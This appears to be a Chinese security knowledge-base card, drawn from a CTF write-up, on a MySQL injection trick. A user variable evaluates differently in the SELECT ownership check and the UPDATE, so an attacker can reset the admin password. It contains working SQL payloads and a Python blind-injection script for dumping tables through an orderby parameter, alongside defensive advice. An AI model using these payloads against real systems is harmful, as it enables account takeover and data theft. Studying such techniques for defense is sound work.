---
id: web-generic-sqli-mysql-uservar-reeval-differential-select-update-id-hijack
title: MySQL 用户变量在同一连接内两次求值不同（@t:=@t:=@t is not null）：SELECT 校验时算出本人 id、UPDATE 时算到 admin 记录的 id 注入绕过
type: scenario
domain: web
path: web/generic/sqli
technique: mysql-uservar-reeval-same-connection-select-check-update-id-differential
tags:
- web
- sqli
- mysql
- user-variable
- check-then-act
- id-injection
- update-bypass
- session-variable
cve: []
severity: high
confidence: medium
status: verified
created: '2026-12-19'
updated: '2026-12-19'
verification:
  verified_by: V1397
  verified_at: '2026-12-19T22:59:16+08:00'
  notes: 已对照原文与图 16/17 核对：select 校验后 update 更新、id 注入、系统变量 @@timestamp/@@pseudo_thread_id 尝试与竞态失败、出题人 PoC id=100001+@a:=@a:=@a is not null、作者构造 id=myid-(myid-adminid)*@t:=@t:=@t is not null 均与原文一致；后台 orderby=username`+%23 注入（图 16）与 updatexml+substr(group_concat(...),i,1)+keyword=admin&action=search 脚本（图 17）一致。用户变量两次求值语义与 MySQL 8.0.13+ 弃用告警为补充说明，未在目标版本实测
url: /docs/web/generic/sqli/web-generic-sqli-mysql-uservar-reeval-differential-select-update-id-hijack/
draft: false
kb_aliases:
- MySQL 用户变量两次求值不同
- '@t:=@t:=@t is not null 绕过'
- 同一连接 select/update 求值差 id 注入
- check-then-act id 注入绕过
---

## 一句话结论

「先 `SELECT ... WHERE id=<输入>` 校验这条记录是不是当前会话用户，再 `UPDATE ... WHERE id=<同一输入>` 改资料/密码」的 check-then-act 流程，若 `id` 可注入且两条语句在同一 MySQL 连接执行，注入 `id = <myid>-(<myid>-<adminid>)*@t:=@t:=@t is not null` 即可：用户变量 `@t` 第一次求值（SELECT 校验）为 0 → 算出 `<myid>` 通过校验；第二次求值（UPDATE）为 1 → 算出 `<adminid>`，改掉 admin 记录（重置管理员密码）。

## 原理

- **两次求值差**：`@t:=@t:=@t is not null` 中 `@t` 初始为 NULL（未赋值）。第一次求值：`NULL IS NOT NULL` → 0，随后 `@t := 0`；同一连接内再求值一次时 `@t` 已是 0（非 NULL）→ `0 IS NOT NULL` → 1，`@t := 1`。即第一次结果为 0，之后为 1。
- **把差值乘成 id**：`myid - (myid-adminid) * expr`，expr=0 得 `myid`，expr=1 得 `adminid`。MySQL 语法里 `@var := expr` 可作 `simple_expr` 参与算术，`:=` 吃掉右侧整个表达式，故此式按 `myid-(myid-adminid)*(@t:=(@t:=@t is not null))` 解析。
- **同连接才成立**：用户变量是连接（session）级状态。SELECT 校验与 UPDATE 必须由同一连接先后执行，且两条语句之间没有别的查询先对 `@t` 求值；连接池下若被分到不同连接则不成立。
- **每语句只求值一次**：每语句内表达式只求值一次（原文场景是 `id` 等值点查），否则 `@t` 会在语句内提前翻成 1。
- **原文演进**：作者先想用随时间/调用变化的系统量（`@@timestamp`、`@@pseudo_thread_id`）构造 `id = myid - @@timestamp mod 2*(myid-adminid)` 让 SELECT 和 UPDATE 算出不同 id，但尝试很久「很难竞争成功」；后来照出题人 PoC `id=100001+@a:=@a:=@a is not null`，改用用户变量求值，`id = myid-(myid-adminid)*@t:=@t:=@t is not null` 可行。
- **后续**：重置 admin 密码登录后台后，后台搜索的 `orderby` 参数可注入（`orderby=username\`+...`），用 `updatexml` 报错 + `keyword=admin&action=search` 子查询 `substr(group_concat(...),i,1)` 逐字符盲注（python 脚本）dump 库表/flag。

## 触发条件

- 输入（本例 `id`）不转义地拼进 SQL 数值上下文（如 `WHERE id = <input>`），可注入算术/赋值表达式（`id` 若被引号包住则需先闭合引号）。
- 业务是「先 SELECT 校验该记录属于当前用户/session → 再 UPDATE/DELETE 同一 id 记录」的 check-then-act，两步复用同一输入。
- 同一连接执行两条语句（连接复用、单请求单连接、存储过程/事务等）。
- MySQL 版本接受表达式内用户变量赋值 `:=`（原文为 2018 年前后的 MySQL 5.x 环境；MySQL 8.0.13 起表达式内设置用户变量被标记为弃用、会告警，实际利用前按目标版本实测）。
- 语句内表达式只求值一次（主键/唯一索引等值点查）；若全表扫描逐行求值，`@t` 在语句内就翻为 1。

## 利用步骤

1. 确认注入点：`id` 带算术/括号时行为变化（`id=<myid>+0` 仍正常、`id=<myid> and 1=1` 被拒），说明 `id` 拼进数值表达式可注入。
2. 取自己的记录 id（`myid`，个人页/接口可得）与 admin 记录 id（`adminid`，常见为 1，可按自增 id 推算）。
3. 在改密码/改资料请求里把 `id` 替换为 `myid-(myid-adminid)*@t:=@t:=@t is not null`：SELECT 校验时表达式为 0 → `id=myid` → 通过「这是当前用户的记录」校验；随后 UPDATE 时表达式变为 1 → `id=adminid` → admin 的密码/字段被改。
4. 用新密码登录 admin 后台；若后台搜索存在 `orderby` 注入，继续用 `updatexml` 报错盲注：`orderby=username` 后接 `updatexml(1,if(1=(if(<条件>,1,0)),1,1),1)`，条件里 `select(substr(group_concat(<列>),<i>,1)) from <表> where <条件>` 逐字符判断，`keyword=admin&action=search` 触发回显。
5. 判断条件可用「响应里是否出现 admin 或报错特征」做布尔 oracle，脚本逐位拼接结果。

## PoC

```text
# 出题人 PoC 形式
id=100001+@a:=@a:=@a is not null

# 适配：SELECT 校验时算出 myid 通过校验，UPDATE 时算出 adminid
id = <myid>-(<myid>-<adminid>)*@t:=@t:=@t is not null
```

```sql
-- 同一连接，myid=5、adminid=1：
-- 第一次求值：@t 为 NULL → @t IS NOT NULL=0 → id = 5 - (5-1)*0 = 5（命中本人）
SELECT * FROM users WHERE id = 5 - (5-1)*@t:=@t:=@t IS NOT NULL;
-- 第二次求值：@t=0 → @t IS NOT NULL=1 → id = 5 - (5-1)*1 = 1（命中 admin）
UPDATE users SET password = '<new>' WHERE id = 5 - (5-1)*@t:=@t:=@t IS NOT NULL;
```

```python
# 后台 orderby 注入盲注骨架（updatexml 报错 + 布尔）
import requests
dic = '''0123456789abcdefghijklmnopqrstuvwxyzABCDEFGHIJKLMNOPQRSTUVWXYZ_{}-'''
table_name = ''
for i in range(1, 200):
    for j in dic:
        data = {
            'orderby': "username`+updatexml(1,if(1=(if((select(substr(group_concat(<col>),%d,1)) from <table>),1,0)),1,1),1)" % i,
            'keyword': 'admin', 'action': 'search',
        }
        r = requests.post(url, cookies=cookie, data=data)
        if 'admin' in r.text:          # 响应出现特征即 oracle=真
            table_name += j
            print(table_name); break
```

## 变体与关联

- **同族「同连接状态让两次求值不同」**：任何会话级状态都行——`@t:=@t+1`（两条语句之间若有其它查询用到该变量需重算次数）、`LAST_INSERT_ID(expr)`、`@t:=NOT @t`（第一次 1 第二次 0，可反着用）；原文最初设想的 `@@timestamp`/`@@pseudo_thread_id`/`RAND()` 等随时间或调用变化的值可构造 `id = myid - f*(myid-adminid)`（f 首次 0 再次 1；用时间变量时 `mod 2*(myid-adminid)` 靠竞态，不稳定）。
- **同方向 SQLi**：web/generic/sqli 下 orderby 注入、updatexml/extractvalue 报错盲注、`floor(rand()*2)` 等卡；本卡的前置是「两次语句同连接同一表达式求值不同」的差分绕过。
- **边界**：用户变量连接级；引号上下文需闭合；`:=` 在 MySQL 8.0.13+ 被弃用告警；若校验与更新各开连接则失效。

## 检测与防御

- **参数化**：`id` 用预处理绑定，SQL 不拼接用户输入；数字参数 `intval` 强转。
- **别两处复用同一输入**：校验与更新各自用服务端取到的记录 id 绑定，或合成一条 `UPDATE ... WHERE id=? AND user_id=?` 原子条件，别让两边各算一遍表达式。
- **权限与审计**：UPDATE 的 WHERE 带 `user_id = session_user`；改密码/敏感字段要求原密码或二次验证；限制同一普通账号对他人记录的写。
- **检测**：审计 `WHERE id = <非纯数字>` 的注入；WAF 关注含 `:=`、`@` 用户变量、`@@` 系统变量的 payload；比对「校验查询」与「更新查询」是否同源同参数。
